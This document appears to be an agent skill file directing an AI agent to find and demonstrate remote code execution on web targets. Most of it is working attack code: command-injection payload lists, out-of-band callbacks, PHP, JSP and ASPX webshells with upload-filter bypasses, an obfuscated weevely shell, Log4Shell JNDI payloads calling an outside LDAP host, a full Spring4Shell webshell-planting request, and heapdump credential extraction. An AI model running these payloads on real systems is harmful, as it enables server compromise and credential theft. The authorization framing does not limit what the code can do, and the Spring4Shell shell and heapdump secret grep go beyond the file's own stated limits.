---
name: rce-webshell
description: "Invoke this skill when the task is finding and demonstrating Remote Code Execution (RCE) on an authorized target: OS command injection via concatenation operators (;|&&) in parameters like host/ip/cmd/ping/domain, server-side template injection chains (Jinja2/Twig/FreeMarker/EL) escalated to code execution, file upload webshell planting (PHP/JSP/ASPX), deserialization RCE (Java/PHP/Python pickle), Log4Shell (CVE-2021-44228), Spring4Shell (CVE-2022-22965), and known RCE CVEs via nuclei. Bug bounty and authorized engagement use only — use minimal PoC commands (id/whoami/hostname), remove webshells immediately after proof."
---

# Remote Code Execution and Webshell Planting

Under an **authorized** engagement, find and demonstrate RCE vulnerabilities. The severity of RCE is critical — it proves full server compromise. Use only minimal proof-of-concept commands (`id`, `whoami`, `hostname`, `cat /etc/hostname`) and immediately clean up any webshell planted. Never execute destructive commands, pivot to other servers, or use gained access to read real user data beyond confirming file system access.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Running `id`, `whoami`, `hostname`, `uname -a` to prove RCE | Running `rm -rf`, `mkfs`, `halt`, `dd` or any destructive command |
| Planting a minimal webshell to confirm file write access | Leaving webshells on the server after the engagement |
| Reading /etc/hostname or /proc/version as file system proof | Reading or exfiltrating real user data via RCE |
| Testing known CVEs with PoC that only reads system info | Chaining RCE into lateral movement or persistence |
| Reporting the finding with one confirming `id` output | Using the RCE to pivot to other internal systems |

## Phase 1: Command injection detection

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
COLLAB_URL="https://<your-id>.oast.pro"

# Start interactsh-client for OOB command injection detection
interactsh-client -server oast.pro &

# Common parameters that pipe user input to OS commands
INJECT_PARAMS=("host" "ip" "domain" "url" "cmd" "exec" "ping" "nslookup" "dig" "traceroute" "query" "hostname" "server" "target" "address" "site" "name" "file" "path" "port" "interface" "gateway")

# OS command injection payloads (all operators)
CMD_PAYLOADS=(
    # Unix
    ";id"
    "||id"
    "&&id"
    "|id"
    "\`id\`"
    "\$(id)"
    ";id;"
    "1;id"
    "127.0.0.1;id"
    # OOB via DNS ping
    ";ping -c1 ${COLLAB_URL}"
    "||nslookup ${COLLAB_URL}"
    "\$(nslookup ${COLLAB_URL})"
    # Windows
    "& whoami"
    "| whoami"
    "&& whoami"
    "; whoami"
)

for param in "${INJECT_PARAMS[@]}"; do
    for payload in "${CMD_PAYLOADS[@]}"; do
        encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('${payload}'))" 2>/dev/null)
        resp=$(curl -s "${TARGET}/api/network?${param}=${encoded}" \
            -H "Cookie: session=${SESSION}" --max-time 10)
        
        # Unix: id output looks like uid=33(www-data)
        if echo "$resp" | grep -qE "uid=[0-9]+\(.+\) gid=[0-9]+"; then
            echo "RCE via COMMAND INJECTION confirmed!"
            echo "Param: ${param}, Payload: ${payload}"
            echo "$resp" | grep -oE "uid=[0-9]+\(.+\) gid=[0-9]+" | head -1
        fi
        # Windows: whoami output
        if echo "$resp" | grep -qiE "^nt authority|^iis apppool|^[a-z]+\\\\[a-z]+$"; then
            echo "WINDOWS RCE via COMMAND INJECTION!"
            echo "Param: ${param}, Payload: ${payload}"
        fi
    done
done

echo "Check interactsh-client for OOB DNS callbacks (blind RCE confirmation)"
```

## Phase 2: commix — automated command injection

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# commix automates command injection detection and exploitation
commix --url="${TARGET}/api/network?host=127.0.0.1" \
    --cookie="session=${SESSION}" \
    --os-cmd="id" \
    --batch 2>/dev/null

# POST body injection
commix --url="${TARGET}/api/ping" \
    --cookie="session=${SESSION}" \
    --data="host=127.0.0.1&timeout=5" \
    --os-cmd="id" \
    --batch 2>/dev/null

# With header injection
commix --url="${TARGET}/api/network" \
    --cookie="session=${SESSION}" \
    --headers="X-Forwarded-For: 127.0.0.1" \
    --os-cmd="id" \
    --batch 2>/dev/null

# Confirm: read /etc/hostname as minimal PoC (non-destructive)
commix --url="${TARGET}/api/network?host=127.0.0.1" \
    --cookie="session=${SESSION}" \
    --os-cmd="cat /etc/hostname" \
    --batch 2>/dev/null
```

## Phase 3: File upload webshell

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Step 1: Find file upload endpoints
UPLOAD_ENDPOINTS=(
    "/api/upload" "/api/files/upload" "/api/image/upload"
    "/api/document/upload" "/api/avatar" "/api/profile/photo"
    "/api/kyc/upload" "/api/attachment" "/upload"
    "/api/import" "/api/files"
)

for endpoint in "${UPLOAD_ENDPOINTS[@]}"; do
    status=$(curl -s -o /dev/null -w "%{http_code}" -X POST "${TARGET}${endpoint}" \
        -H "Cookie: session=${SESSION}" -F "file=@/etc/hostname;type=text/plain")
    [ "$status" != "404" ] && echo "Upload endpoint: ${endpoint} (HTTP $status)"
done

# Step 2: Create minimal PHP webshell
cat > /tmp/probe.php << 'PHPEOF'
<?php echo "RCE_PROBE:" . shell_exec("id"); ?>
PHPEOF

# Step 3: Upload with various bypass techniques
# Direct upload
curl -s -X POST "${TARGET}/api/upload" \
    -H "Cookie: session=${SESSION}" \
    -F "file=@/tmp/probe.php;type=application/x-php" | jq .

# MIME type spoofing — send as image but with PHP extension
curl -s -X POST "${TARGET}/api/avatar" \
    -H "Cookie: session=${SESSION}" \
    -F "avatar=@/tmp/probe.php;type=image/jpeg" | jq .

# Double extension: probe.php.jpg
cp /tmp/probe.php /tmp/probe.php.jpg
curl -s -X POST "${TARGET}/api/upload" \
    -H "Cookie: session=${SESSION}" \
    -F "file=@/tmp/probe.php.jpg;type=image/jpeg" | jq .

# Null byte: probe.php%00.jpg
# (older PHP <5.3 — bypasses extension check)
curl -s -X POST "${TARGET}/api/upload" \
    -H "Cookie: session=${SESSION}" \
    --form-string "filename=probe.php%00.jpg" \
    -F "file=@/tmp/probe.php" | jq .

# .htaccess upload (Apache): make .txt execute as PHP
cat > /tmp/.htaccess << 'HTEOF'
AddType application/x-httpd-php .txt
HTEOF
curl -s -X POST "${TARGET}/api/upload" \
    -H "Cookie: session=${SESSION}" \
    -F "file=@/tmp/.htaccess;filename=.htaccess;type=text/plain" | jq .

# Step 4: Find the uploaded file URL and trigger execution
# (from the upload response)
FILE_URL="<uploaded-file-url-from-response>"
result=$(curl -s "$FILE_URL")
if echo "$result" | grep -q "RCE_PROBE:"; then
    echo "WEBSHELL EXECUTED: $result"
    # IMMEDIATELY clean up
    echo "Removing webshell..."
    curl -s -X DELETE "${TARGET}/api/upload/<file-id>" -H "Cookie: session=${SESSION}"
fi
```

## Phase 4: JSP and ASPX webshell for Java/.NET apps

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# JSP webshell (Tomcat/JBoss/WebLogic)
cat > /tmp/probe.jsp << 'JSPEOF'
<%@ page import="java.io.*" %>
<% Process p = Runtime.getRuntime().exec("id"); 
   BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
   out.println("JSP_RCE:" + r.readLine()); %>
JSPEOF

curl -s -X POST "${TARGET}/api/upload" \
    -H "Cookie: session=${SESSION}" \
    -F "file=@/tmp/probe.jsp;type=text/plain" | jq .

# ASPX webshell (.NET)
cat > /tmp/probe.aspx << 'ASPXEOF'
<%@ Page Language="C#" %>
<%
System.Diagnostics.ProcessStartInfo psi = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c whoami");
psi.RedirectStandardOutput = true;
psi.UseShellExecute = false;
System.Diagnostics.Process p = System.Diagnostics.Process.Start(psi);
Response.Write("ASPX_RCE:" + p.StandardOutput.ReadToEnd());
%>
ASPXEOF

curl -s -X POST "${TARGET}/api/upload" \
    -H "Cookie: session=${SESSION}" \
    -F "file=@/tmp/probe.aspx;type=text/plain" | jq .

# weevely generates obfuscated PHP webshell with encrypted communication
weevely generate "mypassword123" /tmp/weevely_shell.php 2>/dev/null
echo "Generated obfuscated webshell: /tmp/weevely_shell.php"
# After upload: weevely "${TARGET}/uploads/weevely_shell.php" mypassword123
```

## Phase 5: Log4Shell (CVE-2021-44228)

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
COLLAB_URL="<your-id>.oast.pro"

# Log4j JNDI injection — sends LDAP lookup to collaborator
# Inject into all HTTP headers that may be logged

LOG4J_PAYLOAD="\${jndi:ldap://${COLLAB_URL}/log4j-test}"

# Test all common headers
for header in \
    "User-Agent" "X-Forwarded-For" "X-Api-Version" "Accept-Language" \
    "Referer" "X-Forwarded-Host" "X-Client-IP" "X-Remote-Addr" \
    "CF-Connecting-IP" "True-Client-IP" "X-Original-URL"; do
    
    curl -s "${TARGET}/" \
        -H "Cookie: session=${SESSION}" \
        -H "${header}: ${LOG4J_PAYLOAD}" \
        -o /dev/null &
done
wait

# Also test in JSON body fields
curl -s -X POST "${TARGET}/api/login" \
    -H "Content-Type: application/json" \
    -d "{\"username\": \"${LOG4J_PAYLOAD}\", \"password\": \"test\"}" \
    -o /dev/null

# And in URL parameters
curl -s "${TARGET}/api/search?q=${LOG4J_PAYLOAD}" -H "Cookie: session=${SESSION}" -o /dev/null

echo "Check interactsh-client for LDAP/DNS callbacks — Log4Shell confirmed if any received"

# nuclei has Log4Shell templates
nuclei -u "$TARGET" \
    -t vulnerabilities/apache/log4j/ \
    -H "Cookie: session=${SESSION}" \
    -silent 2>/dev/null
```

## Phase 6: Deserialization RCE

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
COLLAB_URL="<your-id>.oast.pro"

# Detect serialized objects in requests
# PHP: starts with O: or a: (base64 encoded)
# Java: starts with rO0AB (base64 of 0xACED 0x0005)
# Python pickle: starts with \x80

# Check cookies and POST body for serialized data
curl -s "${TARGET}/api/user/me" \
    -H "Cookie: session=${SESSION}" \
    -v 2>&1 | grep -iE "Set-Cookie|viewstate|__VIEWSTATE|PHPSESSID" | head -5

# Java deserialization — look for rO0AB in cookies/parameters
echo "Checking for Java serialized objects..."
curl -s "${TARGET}/" -H "Cookie: session=${SESSION}" -v 2>&1 \
    | grep -oP "rO0AB[A-Za-z0-9+/=]+"

# PHP unserialize injection
# Common sinks: unserialize() in cookie, POST body
PHP_SERIAL=$(python3 -c "
import base64
# Simple PHP object that calls __wakeup
payload = b'O:8:\"stdClass\":1:{s:3:\"cmd\";s:2:\"id\";}'
print(base64.b64encode(payload).decode())
")
curl -s "${TARGET}/api/session/restore" \
    -H "Cookie: session=${SESSION};data=${PHP_SERIAL}" \
    -H "Content-Type: application/json" \
    -d "{\"session\": \"${PHP_SERIAL}\"}" | jq .

# Python pickle RCE detection (via nuclei)
nuclei -u "$TARGET" \
    -t vulnerabilities/python/ \
    -H "Cookie: session=${SESSION}" \
    -silent 2>/dev/null
```

## Phase 7: Spring4Shell and framework-specific RCE

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Spring4Shell (CVE-2022-22965) — Java Spring Framework RCE
# Exploit via class.module.classLoader injection
curl -s -X POST "${TARGET}/api/login" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while((a%3Din.read(b))!%3D-1)%7B%20out.println(new%20String(b))%3B%20%7D%20%7D%20%25%7Bsuffix%7Di&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT&class.module.classLoader.resources.context.parent.pipeline.first.prefix=tomcatwar&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=" | jq .

# Use nuclei for comprehensive framework RCE coverage
nuclei -u "$TARGET" \
    -t cves/ \
    -tags rce \
    -H "Cookie: session=${SESSION}" \
    -severity critical,high \
    -silent 2>/dev/null | head -20

# Spring actuator → heapdump → credential extraction
curl -s "${TARGET}/actuator/heapdump" --output /tmp/heapdump.hprof 2>/dev/null
if [ -s /tmp/heapdump.hprof ]; then
    echo "Heapdump downloaded, checking for credentials..."
    strings /tmp/heapdump.hprof | grep -iE "password|secret|token|api_key" | head -10
fi
```

## Tools

| Tool | Use | Notes |
|------|-----|-------|
| curl | Manual command injection probing, file upload | Always available |
| commix | Automated OS command injection detection and exploitation | Available after rebuild |
| weevely | Obfuscated PHP webshell generator/manager | Available after rebuild |
| nuclei | RCE CVE templates (Log4Shell, Spring4Shell, etc.) | `nuclei -t cves/ -tags rce` |
| interactsh-client | OOB DNS/LDAP callbacks for blind RCE (Log4Shell) | Available in image |
| python3 | Payload generation, zip slip creation, response parsing | Always available |

## Completion self-check

- [ ] All parameters accepting hostnames, IPs, or commands were tested for OS injection.
- [ ] OOB DNS callbacks via interactsh confirmed blind command injection if direct output not visible.
- [ ] File upload endpoints were tested with PHP/JSP/ASPX webshells using MIME and extension bypasses.
- [ ] Any uploaded webshell was removed immediately after proof (one `id` output).
- [ ] Log4Shell payload was sent in all major headers (User-Agent, X-Forwarded-For, etc.).
- [ ] nuclei was run with `cves/` templates and `rce` tag for framework-specific vulnerabilities.
- [ ] SSTI was tested on all template rendering endpoints (see traversal-advanced skill for SSTI chain).
- [ ] Evidence includes: payload, endpoint, and `id`/`whoami` output — no data exfiltration or destructive commands.
